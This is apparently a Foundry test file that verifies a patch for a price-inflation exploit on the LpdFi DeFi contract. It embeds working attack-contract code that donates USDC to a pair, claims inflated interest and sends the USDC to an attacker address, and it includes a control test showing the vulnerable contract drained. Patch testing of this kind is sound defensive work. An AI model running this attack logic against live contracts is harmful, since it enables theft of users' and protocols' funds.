// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the LpdFi (Aug 2026) spot-price order inflation.
//
// The fix (patch/fix.diff): getOrder() (and the accountOrders() view) accrue interest on
// min(uAmount, tokenAmount * token.price() / 1e18) instead of on the bare notional uAmount.
// An order whose notional was inflated by a manipulated price at buy() time only earns
// interest on what its deposited LPD is actually worth.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it
// is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-08-LpdFi_exp --match-path test/LpdFi_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPairMin {
    function sync() external;
}

interface ILpdFiMin {
    struct Order {
        uint64 startIssue;
        uint64 lastIssue;
        uint8 status;
        uint256 tokenAmount;
        uint256 uAmount;
        uint256 interestRate;
        uint256 interestClaimable;
        uint256 interestClaimed;
        uint256 interestTop;
    }

    function buy(uint256 uAmount) external;
    function claimInterest(uint256 id) external;
    function getOrder(address account, uint256 orderId) external view returns (Order memory);
    function getIssue() external view returns (uint64);
}

interface IBindingView {
    function parents(address) external view returns (address);
    function root() external view returns (address);
}

interface ILpdFiBinding {
    function binding() external view returns (address);
}

interface ILpdMin {
    function price() external view returns (uint256);
}

address constant P_ATTACKER = 0x5d289266d85EF671561bA3F253FB79327C193f33;
address constant P_ATTACK_CONTRACT = 0x7f5AD0A998Dcb3f5006F0D152BEBC055979EF711;
address constant P_LPD_FI = 0xcE6A6e4413D85A136bBaC8AaE6fB46eAa77F295e;
address constant P_LPD = 0x38763EebE58a69C9CC91876947D9fB83e1273604;
address constant P_USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
address constant P_PAIR = 0x85346d31743796F7d00D675629e32783A968F210;
address constant P_BINDING = 0x902768873a5733870288E96371bC2ca33D4bF916;

/// The claim-phase attack from test/LpdFi_exp.sol (LpdFiExploit), unchanged, so it can be
/// etched over the real attack contract (the order owner) and run against both versions.
contract LpdFiClaimAttack {
    address private immutable profitReceiver;

    constructor(address profitReceiver_) {
        profitReceiver = profitReceiver_;
    }

    function attack() external {
        uint256 dust = IERC20Min(P_USDC).balanceOf(address(this));
        if (dust > 1) {
            IERC20Min(P_USDC).transfer(P_PAIR, dust - 1);
            IPairMin(P_PAIR).sync();
        }
        ILpdFiMin(P_LPD_FI).claimInterest(0);
        uint256 bal = IERC20Min(P_USDC).balanceOf(address(this));
        if (bal > 0) {
            IERC20Min(P_USDC).transfer(profitReceiver, bal);
        }
    }
}

contract LpdFiPatchTest is Test {
    uint256 constant FORK_BLOCK = 113_613_923;
    string constant PATCHED_RUNTIME = "patch/runtime/0xce6a6e4413d85a136bbac8aae6fb46eaa77f295e.hex";

    function setUp() public {
        // BSC offline port 8546, same as test/LpdFi_exp.sol
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(P_LPD_FI, "LpdFi");
        vm.label(P_LPD, "LPD");
        vm.label(P_USDC, "USDC");
        vm.label(P_PAIR, "LPD/USDC pair");
        vm.label(P_ATTACK_CONTRACT, "Attack Contract");
    }

    function _applyPatch() internal {
        vm.etch(P_LPD_FI, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same steps as testExploit(): cross into issue 19, etch the claim logic over the attack
    /// contract (it owns the inflated order 0), claim, forward the USDC to the EOA.
    function _attack() internal returns (uint256 profit, uint256 lpBefore, uint256 lpAfter) {
        vm.warp(block.timestamp + 1);
        assertEq(ILpdFiMin(P_LPD_FI).getIssue(), 19, "issue 19");

        LpdFiClaimAttack logic = new LpdFiClaimAttack(P_ATTACKER);
        vm.etch(P_ATTACK_CONTRACT, address(logic).code);

        lpBefore = IERC20Min(P_PAIR).balanceOf(P_LPD_FI);
        uint256 before = IERC20Min(P_USDC).balanceOf(P_ATTACKER);
        vm.prank(P_ATTACKER);
        LpdFiClaimAttack(P_ATTACK_CONTRACT).attack();
        profit = IERC20Min(P_USDC).balanceOf(P_ATTACKER) - before;
        lpAfter = IERC20Min(P_PAIR).balanceOf(P_LPD_FI);
    }

    /// Control: on the original code one claim on the inflated order empties the LP treasury.
    function test_vulnerable_claimDrainsProtocolLp() public {
        (uint256 profit, uint256 lpBefore, uint256 lpAfter) = _attack();
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: LpdFi LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: LpdFi LP after", lpAfter, 18);
        assertGt(profit, 690_000 ether, "vulnerable LpdFi pays ~693.5k USDC");
        assertLt(lpAfter * 100, lpBefore, "vulnerable LpdFi loses >99% of its LP");
    }

    /// Patched: the same claim only earns interest on what the 214,171 LPD deposit is worth.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        vm.warp(block.timestamp + 1);
        ILpdFiMin.Order memory o = ILpdFiMin(P_LPD_FI).getOrder(P_ATTACK_CONTRACT, 0);
        uint256 backing = o.tokenAmount * ILpdMin(P_LPD).price() / 1e18;
        emit log_named_decimal_uint("patched: order notional uAmount", o.uAmount, 18);
        emit log_named_decimal_uint("patched: deposit value (price before the donation)", backing, 18);
        emit log_named_decimal_uint("patched: interestClaimable", o.interestClaimable, 18);
        assertEq(o.interestClaimable, o.interestRate * backing / 1e8, "interest on the deposit's value");
        vm.warp(block.timestamp - 1); // _attack() does the +1s warp itself

        (uint256 profit, uint256 lpBefore, uint256 lpAfter) = _attack();
        emit log_named_decimal_uint("patched: attacker USDC received", profit, 18);
        emit log_named_decimal_uint("patched: LpdFi LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched: LpdFi LP after", lpAfter, 18);
        // The attack contract donated ~3,441 USDC into the pair first; the claim pays back far less.
        assertLt(profit, 1_000 ether, "no drain: claim pays interest on ~27k of deposit, not 140M");
        assertGt(lpAfter * 1000, lpBefore * 999, "LpdFi keeps >99.9% of its LP");
    }

    /// An honest order bought at the market price still earns its full 0.5% per issue.
    function test_patched_honestOrderEarnsFullInterest() public {
        _applyPatch();
        address alice = makeAddr("alice");
        // The offline fork state only holds the accounts the claim touches; the referral
        // Binding contract is not among them. buy() only asks it binding.parents(msg.sender)
        // != 0, so stand in a stub that reports alice as bound (as Binding.bind() would).
        assertEq(ILpdFiBinding(P_LPD_FI).binding(), P_BINDING, "LpdFi.binding");
        vm.etch(P_BINDING, hex"00");
        vm.mockCall(P_BINDING, abi.encodeCall(IBindingView.parents, (alice)), abi.encode(address(1)));

        uint256 uAmount = 1_000 ether;
        uint256 price = ILpdMin(P_LPD).price();
        uint256 need = uAmount * 1e18 / price;
        deal(P_LPD, alice, need);
        vm.startPrank(alice);
        IERC20Min(P_LPD).approve(P_LPD_FI, type(uint256).max);
        ILpdFiMin(P_LPD_FI).buy(uAmount);
        vm.stopPrank();
        assertEq(IERC20Min(P_LPD).balanceOf(alice), 0, "deposit taken");

        vm.warp(block.timestamp + 1 days); // one full issue later
        ILpdFiMin.Order memory o = ILpdFiMin(P_LPD_FI).getOrder(alice, 0);
        emit log_named_decimal_uint("honest: interestClaimable", o.interestClaimable, 18);
        // Full 0.5% of 1,000 USDC = 5 USDC, minus wei-level rounding of tokenAmount.
        assertApproxEqAbs(o.interestClaimable, 5 ether, 1e9, "full interest");

        uint256 before = IERC20Min(P_USDC).balanceOf(alice);
        vm.prank(alice);
        ILpdFiMin(P_LPD_FI).claimInterest(0);
        uint256 got = IERC20Min(P_USDC).balanceOf(alice) - before;
        emit log_named_decimal_uint("honest: USDC received", got, 18);
        // removeLp returns ~interestClaimable USDC; 99% goes to the user.
        assertApproxEqRel(got, 4.95 ether, 0.001e18, "99% of 5 USDC");
    }
}
